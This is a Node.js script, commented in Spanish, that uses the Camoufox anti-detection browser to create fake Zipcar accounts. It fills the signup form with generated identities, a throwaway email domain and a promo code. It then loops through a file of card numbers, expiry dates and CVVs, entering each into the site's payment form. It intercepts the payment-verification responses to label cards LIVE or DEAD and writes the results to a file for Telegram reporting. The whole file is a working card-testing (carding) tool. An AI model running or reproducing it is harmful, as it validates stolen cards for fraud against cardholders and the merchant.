const fs = require('fs');
const path = require('path');
const { Camoufox } = require('camoufox');
const wait = ms => new Promise(r => setTimeout(r, ms));

// ==================================================
// 📡 FUNCIONES DE REPORTE EN TIEMPO REAL PARA TELEGRAM
// ==================================================
const rutaResultados = path.join(__dirname, 'resultados-temp.json');

// ✅ Reportar tarjeta LIVE
function reportarLive(tarjeta) {
  actualizarDatos('live', tarjeta);
}

// ✅ Reportar tarjeta DEAD
function reportarDead(tarjeta) {
  actualizarDatos('dead', tarjeta);
}

// ✅ Reportar tarjeta con ERROR
function reportarError(tarjeta, mensaje) {
  actualizarDatos('error', tarjeta, mensaje);
}

// ✅ Marcar proceso como COMPLETADO
function reportarCompletado() {
  try {
    if (!fs.existsSync(rutaResultados)) return;
    const datos = JSON.parse(fs.readFileSync(rutaResultados, 'utf8'));
    datos.completado = true;
    fs.writeFileSync(rutaResultados, JSON.stringify(datos, null, 2), 'utf8');
    console.log('✅ Reporte marcado como COMPLETADO');
  } catch (e) {
    console.log('⚠️ Error al finalizar reporte:', e.message);
  }
}

// 🔒 Función interna que escribe en el archivo
function actualizarDatos(tipo, valor, mensaje = '') {
  try {
    if (!fs.existsSync(rutaResultados)) return;
    const datos = JSON.parse(fs.readFileSync(rutaResultados, 'utf8'));
    
    if (tipo === 'live') datos.live.push(valor);
    else if (tipo === 'dead') datos.dead.push(valor);
    else if (tipo === 'error') datos.error.push({ tarjeta: valor, mensaje: mensaje });
    
    fs.writeFileSync(rutaResultados, JSON.stringify(datos, null, 2), 'utf8');
  } catch (e) {
    console.log('⚠️ No se pudo actualizar el reporte:', e.message);
  }
}





// ==================================================
// 💳 LOTE DE TARJETAS — Leído desde archivo temporal
// ==================================================
const rutaArchivo = path.join(__dirname, 'tarjetas-temp.txt');

let LOTES_TARJETAS = [];
if (fs.existsSync(rutaArchivo)) {
  const contenido = fs.readFileSync(rutaArchivo, 'utf8');
  LOTES_TARJETAS = contenido.trim().split('\n').filter(linea => linea);
  console.log(`📥 Tarjetas cargadas: ${LOTES_TARJETAS.length}`);
} else {
  console.error('❌ No se encontró el archivo con tarjetas.');
  process.exit(1);
}
// ==================================================


// --------------------------
// 🎲 Generar datos
// --------------------------
const nombres = ['James', 'Mary', 'John', 'Patricia', 'Robert', 'Jennifer', 'Michael', 'Linda', 'William', 'Elizabeth', 'David', 'Barbara', 'Richard', 'Susan', 'Joseph', 'Jessica', 'Thomas', 'Sarah', 'Charles', 'Karen'];
const apellidos = ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller', 'Davis', 'Rodriguez', 'Martinez', 'Hernandez', 'Lopez', 'Gonzalez', 'Wilson', 'Anderson', 'Thomas', 'Taylor', 'Moore', 'Jackson', 'Martin'];

const aleatorio = (arr) => arr[Math.floor(Math.random() * arr.length)];
const numeroAleatorio = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;

const generarDatos = () => {
  const firstName = aleatorio(nombres);
  const lastName = aleatorio(apellidos);
  const numero = numeroAleatorio(10000, 99999);
  const email = `${firstName.toLowerCase()}.${lastName.toLowerCase()}${numero}@atendu.space`;
  const phone = `612${numeroAleatorio(1000000, 9999999)}`;
  
  const mayus = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const minus = 'abcdefghijklmnopqrstuvwxyz';
  const nums = '0123456789';
  const simb = '!@#$%&';
  
  const password = 
    mayus[numeroAleatorio(0, mayus.length-1)] +
    minus[numeroAleatorio(0, minus.length-1)] +
    nums[numeroAleatorio(0, nums.length-1)] +
    simb[numeroAleatorio(0, simb.length-1)] +
    mayus[numeroAleatorio(0, mayus.length-1)] +
    minus[numeroAleatorio(0, minus.length-1)] +
    nums[numeroAleatorio(0, nums.length-1)] +
    simb[numeroAleatorio(0, simb.length-1)] +
    mayus[numeroAleatorio(0, mayus.length-1)] +
    minus[numeroAleatorio(0, minus.length-1)] +
    nums[numeroAleatorio(0, nums.length-1)] +
    simb[numeroAleatorio(0, simb.length-1)];

  return { firstName, lastName, email, phone, password };
};

// --------------------------
// 💳 Descomponer datos de tarjeta
// --------------------------
const parsearTarjeta = (cadenaTarjeta) => {
  const [numero, mes, año, cvv] = cadenaTarjeta.split('|');
  const fechaExpiracion = `${mes.padStart(2, '0')}/${año.slice(-2)}`;
  return {
    numero: numero.replace(/\s/g, ''),
    expiracion: fechaExpiracion,
    cvv: cvv,
    nombreTitular: ''
  };
};

// --------------------------
// 🚀 Configuración de URLs
// --------------------------
const urlSignup = 'https://my.zipcar.com/signup?plan_key=tiered_lite&market_id=184&term=m&plan_subsegment=basic&promo_code=MONTHOFF';
const urlWallet = 'https://my.zipcar.com/book/account/wallet';

// ==================================================
// 📝 FUNCIONES ADAPTADAS PARA PLAYWRIGHT/CAMOUFOX
// ==================================================

// ✅ Método para escribir en campos de formulario
async function setInputValue(page, selector, value, nombre) {
  try {
    await page.locator(selector).waitFor({ timeout: 20000 });
    await page.locator(selector).fill(value);
    console.log(`✅ ${nombre}: ${value}`);
    return true;
  } catch (e) {
    console.log(`❌ ${nombre}: ${e.message}`);
    return false;
  }
}

// ✅ Método especial para teléfono
async function escribirTelefono(page, selector, numero) {
  try {
    const locator = page.locator(selector);
    await locator.waitFor({ timeout: 5000 });
    await locator.click();
    await locator.fill('');
    await locator.type(numero, { delay: 150 });
    
    const valor = await locator.inputValue();
    const soloDigitos = valor.replace(/\D/g, '');
    
    if (soloDigitos.length >= 10) {
      console.log(`📱 Teléfono: ${valor} ✅`);
      return true;
    } else {
      console.log(`⚠️ Teléfono incompleto: "${valor}" — escribe manualmente: ${numero}`);
      return false;
    }
  } catch (e) {
    console.log(`❌ Error teléfono: ${e.message} — escribe manualmente: ${numero}`);
    return false;
  }
}

// ✅ Escribir en marcos de Adyen
const escribirEnMarcoAdyen = async (frames, buscarId, valor, nombre) => {
  for (const frame of frames) {
    try {
      const input = frame.locator(`input[id*="${buscarId}"]`);
      if (await input.count() > 0) {
        await input.click();
        await input.fill('');
        await input.type(valor, { delay: 80 });
        console.log(`✅ ${nombre}: ${valor}`);
        return true;
      }
    } catch {}
  }
  console.log(`⚠️ No se encontró: ${nombre}`);
  return false;
};

// ✅ Escribir campo normal
const escribirCampo = async (page, selector, valor, nombre) => {
  try {
    const locator = page.locator(selector);
    await locator.waitFor({ timeout: 10000 });
    await locator.click();
    await locator.fill(valor);
    console.log(`✅ ${nombre}: ${valor}`);
    return true;
  } catch (e) {
    console.log(`❌ ${nombre}: ${e.message}`);
    return false;
  }
};

// ==================================================
// 📊 SISTEMA DE CLASIFICACIÓN
// ==================================================
const RESULTADOS = {
  ENVIADAS: [],
  LIVE: [],
  DEAD: [],
  OTROS: []
};
let tarjetaActualClasificar = '';
let pageWallet = null;

function setTarjetaProcesando(cadenaTarjeta) {
  tarjetaActualClasificar = cadenaTarjeta;
  if (!RESULTADOS.ENVIADAS.includes(cadenaTarjeta)) {
    RESULTADOS.ENVIADAS.push(cadenaTarjeta);
  }
}

function mostrarReporteFinal() {
  console.log('\n' + '═'.repeat(70));
  console.log('📊 REPORTE FINAL DE CLASIFICACIÓN');
  console.log('═'.repeat(70));
  console.log(`\n📦 TOTAL DE TARJETAS ENVIADAS: ${RESULTADOS.ENVIADAS.length}`);
  console.log('\n🟢 LIVE (CVC Declined):');
  RESULTADOS.LIVE.length === 0 ? console.log('   Ninguna') : RESULTADOS.LIVE.forEach(t => console.log(`   ${t}`));
  console.log('\n🔴 DEAD (Refused):');
  RESULTADOS.DEAD.length === 0 ? console.log('   Ninguna') : RESULTADOS.DEAD.forEach(t => console.log(`   ${t}`));
  console.log('\n🟡 OTRAS RESPUESTAS:');
  RESULTADOS.OTROS.length === 0 ? console.log('   Ninguna') : RESULTADOS.OTROS.forEach(t => console.log(`   ${t}`));
  console.log('\n' + '═'.repeat(70));
  console.log(`📊 RESUMEN: ${RESULTADOS.ENVIADAS.length} | 🟢 ${RESULTADOS.LIVE.length} LIVE | 🔴 ${RESULTADOS.DEAD.length} DEAD | 🟡 ${RESULTADOS.OTROS.length} Otros`);
  console.log('═'.repeat(70) + '\n');
}

// ✅ Configurar intercepción de respuestas
const configurarIntercepcion = async (page) => {
  await page.route('**/*verify*', async (route, request) => {
    const response = await route.fetch();
    const texto = await response.text();
    console.log('\n📥 RESPUESTA DEL SERVIDOR:');
    console.log('═'.repeat(60));
    console.log(texto);
    console.log('═'.repeat(60) + '\n');
    
    try {
      const json = JSON.parse(texto);
      const motivo = json.refusalReason || json.result || 'Sin motivo';
      if (motivo === 'CVC Declined') {
        RESULTADOS.LIVE.push(tarjetaActualClasificar);
        console.log(`🟢 [LIVE] ${tarjetaActualClasificar} → ${motivo}\n`);
        reportarLive(tarjetaActualClasificar);  // ← ✅ AGREGÁ ESTA LÍNEA
      } else if (motivo === 'Refused') {
        RESULTADOS.DEAD.push(tarjetaActualClasificar);
        console.log(`🔴 [DEAD] ${tarjetaActualClasificar} → ${motivo}\n`);
        reportarDead(tarjetaActualClasificar);  // ← ✅ AGREGÁ ESTA LÍNEA
      } else {
        RESULTADOS.OTROS.push(`${tarjetaActualClasificar} | ${motivo}`);
        console.log(`🟡 [OTRA] ${tarjetaActualClasificar} → ${motivo}\n`);
        reportarError(tarjetaActualClasificar, motivo);  // ← ✅ AGREGÁ ESTA LÍNEA
      }
    } catch {}
    
    await route.fulfill({ response, body: texto });
  });
};

// --------------------------
// 🔍 FUNCIÓN PRINCIPAL
// --------------------------
const ejecutar = async (browser, pageSignup) => {
  const datos = generarDatos();

  console.log('\n' + '═'.repeat(60));
  console.log('📋 DATOS GENERADOS:');
  console.log(datos);
  console.log('═'.repeat(60) + '\n');

  // ⏳ Esperar formulario
  console.log('\n⏳ Esperando formulario...');
  let formularioListo = false;
  let intentos = 0;
  while (!formularioListo && intentos < 120) {
    const cantidad = await pageSignup.locator('input').count();
    if (cantidad >= 5) {
      formularioListo = true;
      console.log(`✅ Formulario detectado — ${cantidad} campos`);
    } else {
      intentos++;
      process.stdout.write(`🔄 Esperando campos... ${cantidad}\r`);
      await wait(20000);
    }
  }

    // 📝 Llenar registro — con ritmo más relajado
  console.log('\n📝 Escribiendo en formulario...\n');
  await wait(2000); // Pausa inicial antes de empezar

  // Nombre
  await setInputValue(pageSignup, '#first-name', datos.firstName, 'Nombre');
  await wait(1500);

  // Apellido
  await setInputValue(pageSignup, '#last-name', datos.lastName, 'Apellido');
  await wait(1500);

  // Correo
  await setInputValue(pageSignup, '#email', datos.email, 'Correo');
  await wait(1500);
  
  // 📱 Teléfono
  console.log('🖱️ Campo teléfono...');
  await pageSignup.locator('input[type="tel"]').hover();
  await wait(800);
  await escribirTelefono(pageSignup, '#phoneNumber', datos.phone);
  await wait(1500);
  
  // Contraseña
  await setInputValue(pageSignup, '#password', datos.password, 'Contraseña');
  await wait(1500);


  // 🍪 Cerrar cookies
  console.log('\n🍪 Cerrando aviso de cookies...');
  try {
    const botonCookie = pageSignup.getByText(/agree|accept cookies/i);
    if (await botonCookie.count() > 0) {
      await botonCookie.first().click();
      console.log('✅ Cookies aceptadas');
    }
  } catch {}
  await wait(1000);

  // ☑️ Marcar casilla SMS
  console.log('☑️ Buscando casilla de SMS...');
  try {
    const casilla = pageSignup.locator('input[type="checkbox"]').filter({ hasText: /I agree to receive SMS/i });
    if (await casilla.count() > 0) {
      if (!await casilla.isChecked()) await casilla.check();
      console.log('✅ Casilla marcada');
    } else {
      // Intento alternativo
      const todas = await pageSignup.locator('input[type="checkbox"]').all();
      for (const cb of todas) {
        const texto = await cb.locator('xpath=..').textContent();
        if (texto && texto.includes('I agree to receive SMS')) {
          if (!await cb.isChecked()) await cb.check();
          console.log('✅ Casilla marcada');
          break;
        }
      }
    }
  } catch (e) {
    console.log('⚠️ Casilla no encontrada:', e.message);
  }
  await wait(12000);

  // 🟢 Crear cuenta
  console.log('🟢 Haciendo clic en: Create account');
  try {
    await pageSignup.getByRole('button', { name: 'Create account' }).click();
    console.log('✅ ¡Botón presionado!');
  } catch {
    const botones = await pageSignup.locator('button').all();
    for (const btn of botones) {
      const texto = await btn.textContent();
      if (texto && texto.trim() === 'Create account') {
        await btn.click();
        console.log('✅ ¡Botón presionado!');
        break;
      }
    }
  }
  await wait(4000);

  // 📂 Navegar a Wallet
  console.log('\n📂 Navegando a Wallet...');
  pageWallet = pageSignup;
  await pageWallet.goto(urlWallet, { waitUntil: 'domcontentloaded', timeout: 60000 });
  console.log('✅ Página de Wallet cargada');
  await wait(3000);

  // 🕵️ Configurar intercepción
  await configurarIntercepcion(pageWallet);

  // CLICK EN WALLET
  console.log('🖱️ Haciendo clic en la pestaña 2...');
  await pageWallet.click('button.tab:nth-child(2)'); // ✅ Cambiado de page. a pageWallet.
  console.log('✅ Clic realizado en la pestaña 2');
  await wait(3000);


  // 🔄 BUCLE — 7 ITERACIONES
  console.log('\n🔄 INICIANDO BUCLE — 7 ITERACIONES\n');

  //for (let iteracion = 1; iteracion <= 7; iteracion++) { numero fijo de tarjetas a procesar
  for (let iteracion = 1; iteracion <= LOTES_TARJETAS.length; iteracion++) {
  
    console.log('╔' + '═'.repeat(58) + '╗');
    console.log(`║   🔄 ITERACIÓN ${iteracion}/7${' '.repeat(40 - String(iteracion).length)}║`);
    console.log('╚' + '═'.repeat(58) + '╝\n');

    const tarjetaActual = LOTES_TARJETAS[iteracion - 1];
    const tarjeta = parsearTarjeta(tarjetaActual);
    tarjeta.nombreTitular = `${datos.firstName} ${datos.lastName}`;
    setTarjetaProcesando(tarjetaActual);

    console.log(`💳 Tarjeta ${iteracion}/7`);
    console.log(`   Número: ${tarjeta.numero}`);
    console.log(`   Expira: ${tarjeta.expiracion}`);
    console.log(`   CVV: ${tarjeta.cvv}\n`);

        // 💳 Agregar método de pago
    console.log('💳 Buscando botón: Add payment method');
    try {
      const botonAgregar = pageWallet.getByText(/Add payment method/i);
      if (await botonAgregar.count() > 0) {
        await botonAgregar.first().click();
        console.log('✅ Botón presionado — esperando que aparezca el formulario de pago...');
        await wait(4000); // ⏳ Esperar a que se abra el formulario
      } else {
        console.log('⚠️ Botón no encontrado');
      }
    } catch (e) {
      console.log('⚠️ Error con botón:', e.message);
    }
    await wait(1000);

    // Marcos de Adyen — dar tiempo a que carguen los iframes
    console.log('⏳ Esperando que carguen los campos de tarjeta...');
    await wait(4000);
    const marcosAdyen = pageWallet.frames().filter(f => f.url().includes('securedFields'));
    console.log(`🔍 Marcos de pago encontrados: ${marcosAdyen.length}`);

    await escribirEnMarcoAdyen(marcosAdyen, 'encryptedCardNumber', tarjeta.numero, 'Número de tarjeta');
    await wait(800);
    await escribirEnMarcoAdyen(marcosAdyen, 'encryptedExpiryDate', tarjeta.expiracion, 'Fecha de vencimiento');
    await wait(800);
    await escribirEnMarcoAdyen(marcosAdyen, 'encryptedSecurityCode', tarjeta.cvv, 'CVV');
    await wait(1000);
    console.log('\n✅ Campos de tarjeta completados');

    // 🏠 Dirección de facturación
    console.log('\n🏠 DIRECCIÓN DE FACTURACIÓN');
    console.log('─'.repeat(60) + '\n');
    await wait(1000); // ⏳ Pausa antes de empezar con dirección

    const DIRECCION = {
      pais: 'United States',
      calle: '21',
      numero: '23',
      codigoPostal: '10001',
      ciudad: 'New York',
      estado: 'New York'
    };

    await escribirCampo(pageWallet, 'input[name="holderName"]', tarjeta.nombreTitular, 'Nombre en tarjeta');
    await wait(700);
    await escribirCampo(pageWallet, 'input[name="street"]', DIRECCION.calle, 'Calle');
    await wait(700);
    await escribirCampo(pageWallet, 'input[name="houseNumberOrName"]', DIRECCION.numero, 'Número');
    await wait(700);
    await escribirCampo(pageWallet, 'input[name="postalCode"]', DIRECCION.codigoPostal, 'Código postal');
    await wait(700);
    await escribirCampo(pageWallet, 'input[name="city"]', DIRECCION.ciudad, 'Ciudad');
    await wait(1000);

    // 🌍 Seleccionar país
    console.log('\n🌍 Seleccionando país...');
    try {
      const inputPais = pageWallet.locator('input[placeholder="Search..."]').first();
      await inputPais.waitFor({ timeout: 15000 }); // ⏳ Más tiempo para que aparezca
      await wait(500);
      await inputPais.click();
      await wait(400);
      await inputPais.fill('');
      await wait(300);
      await inputPais.type(DIRECCION.pais, { delay: 100 });
      await wait(1800); // ⏳ Esperar a que carguen las opciones
      await inputPais.press('ArrowDown');
      await wait(400);
      await inputPais.press('Enter');
      await wait(800);
      console.log('✅ País seleccionado');
    } catch (e) {
      console.log(`⚠️ País: ${e.message}`);
    }

    // ==================================================
    // 🏞️ SELECCIONAR ESTADO
    // ==================================================
    console.log('\n🏞️ Seleccionando estado/provincia...');
    console.log('─'.repeat(60) + '\n');

    try {
      const inputEstado = pageWallet.locator('[id^="adyen-checkout-stateOrProvince-"] > input').first();
      await inputEstado.waitFor({ timeout: 15000 }); // ⏳ Más tiempo para que aparezca
      await wait(500);
      await inputEstado.click();
      await wait(400);
      await inputEstado.fill('');
      await wait(300);
      await inputEstado.type('New York', { delay: 100 });
      await wait(1800); // ⏳ Esperar a que carguen las opciones
      await inputEstado.press('ArrowDown');
      await wait(400);
      await inputEstado.press('Enter');
      await wait(800);
      console.log('✅ Estado seleccionado');
    } catch (e) {
      console.log(`⚠️ Estado: ${e.message}`);
    }


       // ==================================================
    // ➕ CLIC EN BOTÓN: Add Payment Method / Guardar
    // ==================================================
    console.log('\n➕ Haciendo clic en botón de confirmar...');
    try {
      const botonConfirmar = pageWallet.locator('.adyen-checkout__button').first();
      if (await botonConfirmar.count() > 0) {
        await botonConfirmar.click();
        console.log('✅ Botón de confirmar presionado');
      } else {
        console.log('⚠️ No se encontró el botón de confirmar');
      }
    } catch (e) {
      console.log(`⚠️ Error al hacer clic: ${e.message}`);
    }
    await wait(3000);

        // ==================================================
    // 🔄 CLIC EN: Try again / Reintentar
    // ==================================================
    console.log('\n🔄 Buscando botón "Try again"...');
    try {
      const botonReintentar = pageWallet.locator('#payment-error').first();
      if (await botonReintentar.count() > 0) {
        await botonReintentar.click();
        console.log('✅ Botón "Try again" presionado');
      } else {
        console.log('⚠️ No se encontró el botón "Try again"');
      }
    } catch (e) {
      console.log(`⚠️ Error al hacer clic: ${e.message}`);
    }
    await wait(2000);

        // ==================================================
    // ❌ cerrar formulario de pago
    // ==================================================
    console.log('\n❌ Buscando botón de cerrar (X)...');
    try {
      const botonCerrar = pageWallet.locator('button.mwsc-modal-header__close').first();
      if (await botonCerrar.count() > 0) {
        await botonCerrar.scrollIntoViewIfNeeded();
        await wait(300);
        await botonCerrar.click();
        console.log('✅ Botón de cerrar presionado');
      } else {
        console.log('⚠️ No se encontró el botón de cerrar');
      }
    } catch (e) {
      console.log(`⚠️ Error al hacer clic: ${e.message}`);
    }
    await wait(1500);




    // ==================================================
    // ❌ Manejo de errores
    // ==================================================
    console.log('\n❌ Comprobando si hay mensaje de error...');
    try {
      const mensajeError = pageWallet.locator('#payment-error, .adyen-checkout__alert--error').first();
      if (await mensajeError.isVisible({ timeout: 2000 })) {
        const textoError = await mensajeError.textContent();
        console.log(`⚠️ Mensaje de error visible: ${textoError.trim()}`);
      }
    } catch {
      console.log('✅ Sin mensajes de error visibles');
    }

    console.log(`\n⏳ Esperando 2 segundos antes de la siguiente tarjeta...\n`);
    await wait(2000);
  }

  console.log('\n🎉 ¡BUCLE COMPLETADO! — Se procesaron las 7 tarjetas\n');
  mostrarReporteFinal();
  reportarCompletado();  // ← ✅ AGREGÁ ESTA LÍNEA


  // 🎉 Resumen final
  console.log('\n' + '═'.repeat(60));
  console.log('🎉 PROCESO COMPLETADO');
  console.log('═'.repeat(60));
  console.log('\n📋 Credenciales de la cuenta:');
  console.log('   📧 Correo:   ', datos.email);
  console.log('   🔑 Contraseña:', datos.password);
  console.log('\n💡 Navegador Camoufox abierto — presiona Ctrl+C para cerrar');

  // ✅ CIERRE AUTOMÁTICO DEL NAVEGADOR
  console.log('\n🔒 Cerrando navegador automáticamente...');
  await browser.close();
  console.log('✅ Navegador cerrado — Proceso finalizado ✅');
};

// --------------------------
// 🚀 INICIAR CAMOUFOX sin proxie
// --------------------------
const main = async () => {
  console.log('🚀 Iniciando Camoufox...');
  
  const browser = await Camoufox({
    headless: true,
  });

  const page = await browser.newPage();
  page.setDefaultTimeout(60000);

  console.log('✅ Navegador Camoufox listo');
  console.log('💡 Si aparece CAPTCHA, resuélvelo manualmente');

  await page.goto(urlSignup, {
    waitUntil: 'domcontentloaded',
    timeout: 120000
  });

  await ejecutar(browser, page);

};
main().catch(err => console.error('\n❌ Error:', err));
